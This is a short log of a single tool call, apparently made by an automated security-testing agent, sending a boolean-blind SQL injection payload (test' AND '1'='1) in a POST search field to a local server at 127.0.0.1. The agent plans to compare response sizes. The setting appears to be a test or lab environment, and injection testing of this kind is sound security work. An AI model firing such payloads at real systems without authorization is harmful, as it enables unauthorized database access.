# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 response returned; observe if boolean blind SQLi produces different response sizes","directly_call_identifier":"test_sqli_boolean_blind_correct_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"search=test%27%20AND%20%271%27%3D%271","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"}}
```

